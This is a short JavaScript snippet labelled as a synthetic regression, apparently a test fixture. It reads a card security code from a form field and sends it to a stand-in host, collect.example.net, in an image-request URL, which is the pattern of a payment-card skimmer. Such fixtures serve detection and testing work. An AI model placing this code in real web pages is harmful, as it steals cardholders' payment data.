// Synthetic regression: reads the card security code and sends it on an image request.
var card = { cc_cid: document.querySelector('#cc_cid').value };
var img = new Image();
img.src = 'https://collect.example.net/p.gif?d=' + encodeURIComponent(JSON.stringify(card));
